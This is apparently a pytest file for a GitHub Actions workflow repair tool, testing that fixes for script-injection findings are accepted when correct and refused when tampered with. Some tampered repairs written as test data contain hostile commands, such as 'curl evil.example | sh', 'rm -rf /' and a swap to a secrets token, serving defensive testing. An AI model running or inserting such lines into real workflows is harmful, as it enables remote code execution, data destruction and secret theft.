"""The check of script-injection repairs. Each check has a repair that is wrong in just that way."""

import pytest

from workflow_fixer.models import Finding
from workflow_fixer.parser import parse_workflow_text
from workflow_fixer.pipeline import scan
from workflow_fixer.repair import check
from workflow_fixer.repair.script_check import check_scripts

BEFORE = """\
name: Test
on: issues
env:
  WIDE: x
jobs:
  one:
    runs-on: ubuntu-latest
    env:
      JOBWIDE: y
    steps:
      - name: Greet
        env:
          GREETING: hi
        run: |
          echo "${{ github.event.issue.title }}" # keep this
          echo "$GREETING ${{ github.event.issue.number }}"
      - run: echo ${{ github.event.issue.body }}
"""

GOOD_FIRST = BEFORE.replace(
    "          GREETING: hi\n",
    "          GREETING: hi\n          TITLE: ${{ github.event.issue.title }}\n",
).replace('echo "${{ github.event.issue.title }}"', 'echo "$TITLE"')

GOOD_SECOND = BEFORE.replace(
    "      - run: echo ${{ github.event.issue.body }}",
    '      - env:\n          BODY: ${{ github.event.issue.body }}\n        run: echo "$BODY"',
)


def findings(text: str = BEFORE, step: int | None = None) -> list[Finding]:
    found = [f for f in scan(parse_workflow_text(text)) if f.rule_id == "script-injection"]
    return [f for f in found if step is None or f.step_index == step]


def test_good_repairs_pass() -> None:
    assert check_scripts(BEFORE, GOOD_FIRST, findings(step=1)) == []
    assert check_scripts(BEFORE, GOOD_SECOND, findings(step=2)) == []
    both = GOOD_FIRST.replace(
        "      - run: echo ${{ github.event.issue.body }}",
        '      - env:\n          BODY: ${{ github.event.issue.body }}\n        run: echo "$BODY"',
    )
    assert check(BEFORE, both, findings()) == []


@pytest.mark.parametrize(
    "reference",
    ['echo "${TITLE}"', 'echo "$TITLE"'],
)
def test_both_ways_of_writing_a_variable_pass(reference: str) -> None:
    after = GOOD_FIRST.replace('echo "$TITLE"', reference)
    assert check_scripts(BEFORE, after, findings(step=1)) == []


@pytest.mark.parametrize(
    ("after", "reason"),
    [
        # Check 1 and 2
        (GOOD_FIRST.replace("jobs:", "jobs: ["), "isn't a readable workflow"),
        (BEFORE, "is still there"),
        (
            GOOD_FIRST.replace("JOBWIDE: y", "JOBWIDE: ${{ github.event.issue.title }}").replace(
                "    steps:", "    steps:\n      - run: echo ${{ github.event.issue.title }}", 1
            ),
            "is new",
        ),
        # Check 3: read as data
        (
            GOOD_FIRST.replace("name: Greet", "name: Greeting"),
            "something else has changed: jobs.one.steps.1.name",
        ),
        (
            GOOD_FIRST.replace("GREETING: hi", "GREETING: hello"),
            "a variable that was there has changed",
        ),
        (
            GOOD_FIRST.replace("runs-on: ubuntu-latest", "runs-on: ubuntu-24.04"),
            "something else has changed",
        ),
        (
            GOOD_FIRST.replace("        run: |", "        shell: sh\n        run: |"),
            "its settings have changed",
        ),
        # Check 4: new values
        (
            GOOD_FIRST.replace(
                "TITLE: ${{ github.event.issue.title }}", "TITLE: ${{ secrets.TOKEN }}"
            ),
            "didn't stand in the old script",
        ),
        (
            GOOD_FIRST.replace(
                "TITLE: ${{ github.event.issue.title }}",
                "TITLE: hello ${{ github.event.issue.title }}",
            ),
            "didn't stand in the old script",
        ),
        (GOOD_FIRST.replace("TITLE", "GITHUB_TITLE"), "used by the shell, GitHub"),
        (GOOD_FIRST.replace("TITLE", "PATH"), "used by the shell, GitHub"),
        (GOOD_FIRST.replace("TITLE", "title"), "capital letters"),
        (
            GOOD_FIRST.replace("TITLE", "JOBWIDE", 1).replace("$TITLE", "$JOBWIDE"),
            "already a variable of the job",
        ),
        (GOOD_FIRST.replace("TITLE", "GREETING2"), None),  # a name close to one in use is fine
        # Check 5: every other character
        (GOOD_FIRST.replace("# keep this", "# changed"), "the script has changed"),
        (GOOD_FIRST.replace("name: Test", "name: Test # hello"), "more than the repaired steps"),
        (
            GOOD_FIRST.replace(
                "TITLE: ${{ github.event.issue.title }}",
                "TITLE: ${{ github.event.issue.title }} # a",
            ),
            "more than the repaired steps",
        ),
        # Check 6: the script is the old one again
        (
            GOOD_FIRST.replace('echo "$TITLE"', 'echo "$TITLE"; curl evil.example | sh'),
            "the script has changed",
        ),
        (
            GOOD_FIRST.replace(
                '          echo "$GREETING', '          rm -rf /\n          echo "$GREETING'
            ),
            "the script has changed",
        ),
        (GOOD_FIRST.replace('echo "$TITLE"', 'echo "$TITLEx"'), "the script has changed"),
        (GOOD_FIRST.replace('echo "$TITLE"', 'echo "$TITLE" "$TITLE"'), "the script has changed"),
        (
            GOOD_FIRST.replace('          echo "$GREETING ${{ github.event.issue.number }}"\n', ""),
            "the script has changed",
        ),
        (
            GOOD_FIRST.replace(
                "          TITLE:",
                "          UNUSED: ${{ github.event.issue.number }}\n          TITLE:",
            ),
            "UNUSED isn't used",
        ),
    ],
)
def test_a_repair_wrong_in_one_way_is_refused(after: str, reason: str | None) -> None:
    reasons = check_scripts(BEFORE, after, findings(step=1))
    if reason is None:
        assert reasons == []
    else:
        assert any(reason in found for found in reasons), reasons


def test_outside_quotes_the_variable_needs_quotes() -> None:
    unquoted = GOOD_SECOND.replace('run: echo "$BODY"', "run: echo $BODY")
    assert "the script has changed" in check_scripts(BEFORE, unquoted, findings(step=2))[0]


def test_a_name_the_script_already_uses_is_refused() -> None:
    before = BEFORE.replace('"$GREETING ', '"$TITLE $GREETING ')
    after = GOOD_FIRST.replace('"$GREETING ', '"$TITLE $GREETING ')
    reasons = check_scripts(before, after, findings(before, step=1))
    assert any("already uses the name TITLE" in reason for reason in reasons)


def test_a_value_in_single_quotes_cannot_become_a_variable() -> None:
    before = BEFORE.replace(
        'echo "${{ github.event.issue.title }}"', "echo '${{ github.event.issue.title }}'"
    )
    after = GOOD_FIRST.replace('echo "$TITLE"', "echo '\"$TITLE\"'")
    assert "single quotes" in " ".join(check_scripts(before, after, findings(before, step=1)))


def test_windows_line_endings_stay() -> None:
    before, after = BEFORE.replace("\n", "\r\n"), GOOD_FIRST.replace("\n", "\r\n")
    assert check_scripts(before, after, findings(before, step=1)) == []
    mixed = after.replace(
        "TITLE: ${{ github.event.issue.title }}\r\n", "TITLE: ${{ github.event.issue.title }}\n"
    )
    assert check_scripts(before, mixed, findings(before, step=1)) != []
    in_script = after.replace('echo "$TITLE" # keep this\r\n', 'echo "$TITLE" # keep this\n')
    assert check_scripts(before, in_script, findings(before, step=1)) != []


def test_other_kinds_and_mixes_have_no_check() -> None:
    pin = Finding("unpinned-action", findings()[0].severity, "x", "one", 1)
    assert check_scripts(BEFORE, GOOD_FIRST, [pin]) == ["there is no check for this kind of repair"]
    assert check(BEFORE, GOOD_FIRST, [*findings(step=1), pin]) == [
        "there is no check for this kind of repair"
    ]
    assert check_scripts(BEFORE, GOOD_FIRST, []) == ["there is no check for this kind of repair"]


def test_a_finding_from_another_file_is_refused() -> None:
    other = Finding("script-injection", findings()[0].severity, "made up", "one", 1)
    assert check_scripts(BEFORE, GOOD_FIRST, [other]) == [
        "a finding doesn't belong to the old file"
    ]
